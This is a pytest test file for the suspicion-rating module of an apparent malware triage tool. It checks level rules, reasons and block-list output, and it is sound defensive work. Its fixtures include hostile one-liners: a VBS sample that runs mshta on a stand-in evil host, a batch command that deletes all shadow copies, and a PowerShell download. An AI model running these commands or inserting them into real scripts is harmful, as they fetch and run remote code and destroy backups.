"""slk/suspicion.py: the rule, the reasons with their places, and what may reach the block lists. All addresses are invented."""
import os
import pytest
import docbuild as b
from slk import detect, explain, pipeline, report, suspicion as s
from test_documents import MACRO, U

R = lambda *xs: [dict(what='x', strength=x, where='y') for x in xs]


@pytest.mark.parametrize('xs, want', [(('decisive',), 'high'), (('strong', 'strong'), 'high'), (('strong', 'medium', 'medium'), 'high'), (('strong', 'medium'), 'medium'), (('strong',), 'medium'), (('medium', 'medium'), 'medium'),
                                      (('medium',), 'low'), (('weak',) * 3, 'low'), (('weak',) * 2, 'nothing found'), ((), 'nothing found')])
def test_rule(xs, want): assert s.level(R(*xs)) == want


def test_unseen_parts_are_never_nothing_found(): assert s.level([], True) == s.level(R('medium'), True) == 'not judged' and s.level(R('decisive'), True) == 'high'


def run(tmp_path, files: dict, name='case'):
    d = tmp_path / name; d.mkdir()
    for n, raw in files.items(): (d / n).write_bytes(raw)
    out = str(tmp_path / (name + '_out')); res = pipeline.run_case(str(d), out); report.write_report(res, out); counts = detect.write(res, out)
    return res, out, counts, {r['file']: r['suspicion'] for r in res['files']}


def test_phishing_mail_end_to_end(tmp_path):
    """A document with a downloading macro inside a ZIP: both are rated high with places, and its address and hashes reach the lists."""
    doc = b.ole(b.vba({'ThisDocument': MACRO}))
    res, out, counts, got = run(tmp_path, {'mail.zip': b.zipped({'offer.doc': doc, 'readme.txt': 'hello, see http://vendor-site.buzz/help'})})
    assert (got['mail.zip']['level'], got['offer.doc']['level'], got['readme.txt']['level']) == ('high', 'high', 'nothing found')
    assert got['mail.zip']['reasons'][0]['what'] == 'holds offer.doc, rated high' and all(r['where'] for v in got.values() for r in v['reasons'])
    read = lambda n: open(os.path.join(out, 'detect', n), encoding='utf-8').read()
    assert read('block-url.txt').split() == [U.split('//')[1]] and read('block-domain.txt').split() == ['files.evil-host.buzz'] and len(read('sha256.txt').split()) == 2
    assert 'vendor-site.buzz' in read('held-back.csv')
    md = open(os.path.join(out, 'report.md'), encoding='utf-8').read(); assert '## How suspicious' in md and "does not mean safe" in md
    assert 'Suspicion: high' in report.summary(res)


def test_address_of_a_file_not_rated_high_is_held_back(tmp_path):
    _, out, counts, got = run(tmp_path, {'get.ps1': f"iwr '{U}' -OutFile x.zip".encode()})
    assert got['get.ps1']['level'] == 'low' and not counts['url'] and 'not rated high' in open(os.path.join(out, 'detect', 'held-back.csv'), encoding='utf-8').read()


@pytest.mark.parametrize('name, raw, want', [
    ('invoice.pdf.lnk', b.lnk('C:\\Program Files\\App\\app.exe'), 'high'), ('a.rar', b'Rar!\x1a\x07\x01\0' + bytes(50), 'not judged'), ('a.exe', b'MZ' + bytes(300), 'not judged'), ('n.txt', b'just a note', 'nothing found'),
    ('v.vbs', b'u = "http://files.evil" & "-host.buzz/a"\nCreateObject("WScript.Shell").Run "mshta " & u, 0', 'high'), ('v.ps1', b"$u='https://vendor-site.buzz'+'/setup.exe'\nStart-Process $u", 'nothing found'),
    ('a.bat', b'@echo off\r\nvssadmin delete shadows /all /quiet', 'high'), ('locked.pdf', b.pdf({1: '<<>>'}).replace(b'/Root 1 0 R', b'/Root 1 0 R /Encrypt 9 0 R'), 'not judged')])
def test_levels(tmp_path, name, raw, want): assert run(tmp_path, {name: raw})[3][name]['level'] == want


def _res(**f):
    """A result with one program, a borrowed or unsigned one."""
    r = dict(file='host.exe', type='exe', sha256='a' * 64, size=1, flags=[], signature=dict(status='valid'), at=dict(imports='import table RVA 0x30'), **f)
    a = dict(name='host.exe', file='host.exe', sha256='a' * 64, api_sites=[], iocs=[], capability=dict(findings=[dict(what='writes code into another process and starts it', strength='strong', where='import table RVA 0x10', seen='WriteProcessMemory'), dict(what='downloads a file', strength='medium', where='RVA 0x11', seen='URLDownloadToFileW')]))
    return dict(files=[r], pe_analysis=[a], derived=[], families=[], docs=[])


def test_signed_programs_are_not_blamed_for_what_they_can_do():
    res = _res(); s.assess(res); assert res['files'][0]['suspicion']['level'] == 'nothing found'
    res['files'][0]['signature'] = dict(status='unsigned'); s.assess(res); assert res['files'][0]['suspicion']['level'] == 'medium'
    res['files'][0]['signature'] = dict(status='valid'); res['pe_analysis'][0]['api_sites'] = [dict(rva=0x99, resolved={'x': ['connect']})] * 4; s.assess(res); assert res['files'][0]['suspicion']['level'] == 'high'


def test_genuine_program_next_to_a_bad_dll():
    res = _res(non_system_imports=['Bad.dll!Start']); res['files'].append(dict(file='bad.dll', type='dll', sha256='b' * 64, size=1, flags=['filler export names (A1)'], signature=dict(status='unsigned'), at=dict(exports='export table RVA 0x40')))
    s.assess(res); host = res['files'][0]['suspicion']; assert host['level'] == 'medium' and host['reasons'][0] == dict(what='loads Bad.dll, which is here and rated high', strength='strong', where='import table RVA 0x30')
    assert 'a' * 64 not in detect.evidence(res) and 'b' * 64 in detect.evidence(res)                  # the borrowed program's hash is never listed


def test_many_reasons_are_cut_in_the_table():
    res = _res(); s.assess(res); res['files'][0]['suspicion'] = dict(level='high', reasons=R(*['strong'] * 12)); t = s.rows(res); assert len(t) == 9 and '4 more' in t[-1]['reason']


def test_explain_still_reads_the_file_table(tmp_path):
    _, out, _, _ = run(tmp_path, {'a.js': b'var a = 1;', 'b.txt': b'note'}); md = open(os.path.join(out, 'report.md'), encoding='utf-8').read()
    got = explain.files(md); assert {f['name'] for f in got} == {'a.js', 'b.txt'}


def test_archives_are_not_called_disk_images(tmp_path):
    _, out, _, _ = run(tmp_path, {'a.zip': b.zipped({'x.js': 'var a = 1;'}), 'b.zip': b.zipped({'y.js': 'var b = 1;'})})
    assert explain.images(open(os.path.join(out, 'report.md'), encoding='utf-8').read()) == []


def test_two_files_rated_medium_do_not_make_their_archive_high():
    """An ordinary installer with two such programs was rated high, and its hash went to the block lists."""
    one, two = _res(), _res()
    for r in (one, two): r['pe_analysis'][0]['capability']['findings'] = [dict(what=w, strength='medium', where='import table', seen='') for w in ('installs a Windows service', 'reads saved passwords')]
    for r, h, n in ((one, 'b' * 64, 'x.dll'), (two, 'c' * 64, 'y.dll')): r['files'][0].update(file=n, sha256=h, origin='setup.msi:0x10', signature=dict(status='unsigned')); r['pe_analysis'][0].update(name=n, file=n, sha256=h)
    box = dict(file='setup.msi', type='data', sha256='d' * 64, size=1, flags=[], contains=['b' * 64, 'c' * 64])
    res = dict(files=[box, one['files'][0], two['files'][0]], pe_analysis=[one['pe_analysis'][0], two['pe_analysis'][0]], derived=[], families=[], docs=[]); s.assess(res)
    assert [r['suspicion']['level'] for r in res['files']] == ['medium'] * 3 and [w['strength'] for w in box['suspicion']['reasons']] == ['strong', 'weak']
    two['pe_analysis'][0]['capability']['findings'][0]['strength'] = one['pe_analysis'][0]['capability']['findings'][0]['strength'] = 'strong'; s.assess(res); assert box['suspicion']['level'] == 'high'      # strong evidence in two files does add up
